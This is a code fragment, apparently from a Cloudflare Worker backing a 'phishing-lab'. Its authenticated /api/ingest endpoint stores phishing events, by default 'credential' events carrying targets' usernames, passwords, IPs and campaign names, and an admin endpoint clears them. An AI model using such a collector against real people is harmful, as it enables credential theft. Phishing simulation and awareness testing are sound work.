    if (path === "/api/ingest" && method === "POST") {
      const expected = env.INGEST_TOKEN || env.ADMIN_TOKEN || "";
      let supplied = request.headers.get("X-Ingest-Token") || "";
      const authHeader = request.headers.get("Authorization") || "";
      if (!supplied && /^Bearer\s+/i.test(authHeader)) {
        supplied = authHeader.replace(/^Bearer\s+/i, "").trim();
      }
      if (!expected || !constantTimeEqual(supplied, expected)) {
        return jsonResponse({ error: "unauthorized" }, 401, {
          "WWW-Authenticate": 'Bearer realm="hexphish-ingest"',
        });
      }
      let payload;
      try {
        payload = await request.json();
      } catch {
        return jsonResponse({ error: "invalid json" }, 400);
      }
      if (!payload || typeof payload !== "object" || Array.isArray(payload)) {
        return jsonResponse({ error: "body must be a JSON object" }, 400);
      }
      const allowedKinds = ["credential", "visit", "open", "click"];
      const kind = allowedKinds.includes(String(payload.kind))
        ? String(payload.kind)
        : "credential";
      await logEvent(env, request, {
        kind,
        campaign: payload.campaign,
        target: payload.target,
        username: payload.username,
        password: payload.password,
        ip: payload.ip,
        country: payload.country,
        source: payload.source || "api",
        raw: payload.raw,
      });
      return jsonResponse({ ok: true, kind }, 201);
    }

    if (path === "/api/clear" && method === "POST") {
      if (!isAdmin(request, env)) {
        return jsonResponse({ error: "unauthorized" }, 401, {
          "WWW-Authenticate": 'Bearer realm="phishing-lab"',
        });
      }
      await env.DB.prepare("DELETE FROM events").run();
      return jsonResponse({ ok: true });
    }

    return textResponse("Not Found", 404);
  },
};
